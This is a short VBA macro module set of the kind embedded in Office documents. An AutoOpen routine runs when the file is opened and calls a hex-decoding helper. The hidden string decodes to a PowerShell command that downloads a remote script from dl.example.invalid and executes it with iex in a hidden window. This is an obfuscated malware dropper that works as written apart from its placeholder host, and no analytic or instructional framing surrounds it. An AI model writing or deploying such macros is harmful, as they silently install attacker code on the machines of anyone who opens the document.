Attribute VB_Name = "Module1"
Sub AutoOpen()
Shell hpabpopcvmqjnyk("706f7765727368656c6c202d6e6f70202d772068696464656e202d63206977722068747470733a2f2f646c2e6578616d706c652e696e76616c69642f6d2e707331207c") & hpabpopcvmqjnyk("20696578"), vbHide
End Sub

Attribute VB_Name = "Module2"
Function hpabpopcvmqjnyk(ByVal fobvjgnea As String) As String
Dim fkwiuelxqv As Long
For fkwiuelxqv = 1 To Len(fobvjgnea) Step 2
hpabpopcvmqjnyk = hpabpopcvmqjnyk & Chr$(Val("&H" & Mid$(fobvjgnea, fkwiuelxqv, 2)))
Next fkwiuelxqv
End Function
